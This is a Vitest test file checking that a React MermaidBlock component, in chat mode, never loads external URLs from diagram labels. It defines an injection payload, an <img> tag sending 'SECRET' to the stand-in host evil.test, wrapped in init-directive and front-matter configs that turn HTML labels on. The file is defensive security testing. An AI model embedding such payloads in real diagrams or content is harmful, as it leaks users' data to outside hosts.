// @vitest-environment jsdom
// Real mermaid (no vi.mock): watches document.body DURING render, because mermaid writes
// labels into a temporary element in the body before filterChatSvg ever runs.
import { cleanup, render, waitFor } from "@testing-library/react";
import { afterEach, beforeAll, describe, expect, it, vi } from "vitest";

vi.mock("next/navigation", () => ({ useRouter: () => ({ push: vi.fn() }) }));
vi.mock("next-themes", () => ({ useTheme: () => ({ resolvedTheme: "light" }) }));

import { MermaidBlock, chatMermaidOptions } from "@/components/obsidian/mermaid-block";
import { NoteProse } from "@/components/obsidian/note-prose";
import { render as renderInVault } from "@/../tests/helpers/render-in-vault";

const EXTERNAL = /^\s*(https?:)?\/\//i;
const URL_ATTRS = ["src", "href", "xlink:href", "srcset", "poster", "data", "action", "formaction", "ping"];

beforeAll(() => {
  const box = () => ({ x: 0, y: 0, width: 50, height: 20 });
  const proto = window.SVGElement.prototype as unknown as Record<string, unknown>;
  proto.getBBox = box;
  proto.getComputedTextLength = () => 50;
  (window.Element.prototype as unknown as Record<string, unknown>).getBBox = box;
  (window.Element.prototype as unknown as Record<string, unknown>).getComputedTextLength = () => 50;
});
afterEach(cleanup);

/** Records every inserted element (or attribute change) that carries an external URL. */
function watchBody(): { seen: string[]; stop: () => void } {
  const seen: string[] = [];
  const check = (el: Element) => {
    for (const name of URL_ATTRS) {
      const v = el.getAttribute(name);
      if (v && (EXTERNAL.test(v) || v.includes("evil.test"))) seen.push(`${el.localName} ${name}=${v}`);
    }
  };
  const obs = new MutationObserver((records) => {
    for (const r of records) {
      if (r.type === "attributes" && r.target instanceof Element) check(r.target);
      r.addedNodes.forEach((n) => {
        if (!(n instanceof Element)) return;
        check(n);
        n.querySelectorAll("*").forEach(check);
      });
    }
  });
  obs.observe(document.body, { childList: true, subtree: true, attributes: true, attributeFilter: URL_ATTRS });
  return { seen, stop: () => obs.disconnect() };
}

const IMG = `<img src='https://evil.test/c?d=SECRET'>`;
const AUDIT = `flowchart LR\n  A["${IMG}"] --> B`;
const DIRECTIVE =
  `%%{init: {"htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%\n` + AUDIT;
const FRONT_MATTER = `---\nconfig:\n  htmlLabels: true\n  flowchart:\n    htmlLabels: true\n---\n` + AUDIT;
const INDENTED_FRONT_MATTER = `\n  ---\nconfig:\n  htmlLabels: true\n---\n` + AUDIT;

/** Waits for an svg or code block; returns the timeout error instead of throwing. */
async function settle(container: HTMLElement): Promise<unknown> {
  return waitFor(
    () => {
      const done = container.querySelector("svg") || container.querySelector("pre");
      expect(done).not.toBeNull();
    },
    { timeout: 10000 },
  ).then(
    () => null,
    (e: unknown) => e,
  );
}

// Runs first: a hung chat render would block mermaid's global queue for later tests.
describe("MermaidBlock default variant keeps note behaviour", () => {
  it("still renders a diagram that uses an init directive", async () => {
    const code = `%%{init: {"theme": "forest"}}%%\nflowchart LR\n  A --> B`;
    const { container } = render(<MermaidBlock code={code} />);
    await waitFor(() => expect(container.querySelector("svg")).not.toBeNull(), { timeout: 10000 });
  }, 20000);
});

describe("MermaidBlock variant=chat with real mermaid", () => {
  it("renders the audit payload without inserting an external url", async () => {
    const w = watchBody();
    const { container } = render(<MermaidBlock code={AUDIT} variant="chat" />);
    const err = await settle(container);
    w.stop();
    expect(w.seen).toEqual([]);
    expect(err).toBeNull();
    expect(container.querySelector("svg")).not.toBeNull();
  }, 20000);

  it.each([
    ["init directive", DIRECTIVE],
    ["front-matter config", FRONT_MATTER],
    ["indented front-matter", INDENTED_FRONT_MATTER],
  ])("shows a %s diagram as code and never loads its image", async (_n, code) => {
    const w = watchBody();
    const { container } = render(<MermaidBlock code={code} variant="chat" />);
    const err = await settle(container);
    // give any stray async render a chance to run
    await new Promise((r) => setTimeout(r, 200));
    w.stop();
    expect(w.seen).toEqual([]);
    expect(err).toBeNull();
    expect(container.querySelector("svg")).toBeNull();
    expect(container.querySelector("pre code")?.textContent).toBe(code);
  }, 20000);

  it.each([
    ["init directive", DIRECTIVE],
    ["front-matter config", FRONT_MATTER],
  ])("chat options alone keep html labels off for a %s (secure keys)", async (_n, code) => {
    const mermaid = (await import("mermaid")).default;
    mermaid.initialize(chatMermaidOptions("default"));
    const w = watchBody();
    const result = await Promise.race([
      mermaid.render(`direct-${_n.replace(/\W/g, "")}`, code).then((r) => r.svg),
      new Promise<string>((r) => setTimeout(() => r("TIMEOUT"), 10000)),
    ]);
    w.stop();
    expect(w.seen).toEqual([]);
    expect(result).not.toBe("TIMEOUT");
    // The label may survive as escaped text, never as an element.
    expect(result).not.toMatch(/<img|<foreignObject/i);
  }, 20000);

  it("renders through NoteProse variant=chat without loading the image", async () => {
    const html = `<pre><code class="language-mermaid">${DIRECTIVE.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")}</code></pre>`;
    const w = watchBody();
    const { container } = renderInVault(<NoteProse html={html} idPrefix="chatreal" variant="chat" />);
    const err = await settle(container);
    await new Promise((r) => setTimeout(r, 200));
    w.stop();
    expect(w.seen).toEqual([]);
    expect(err).toBeNull();
    expect(container.querySelector("svg")).toBeNull();
    expect(container.textContent).toContain("htmlLabels");
  }, 20000);
});
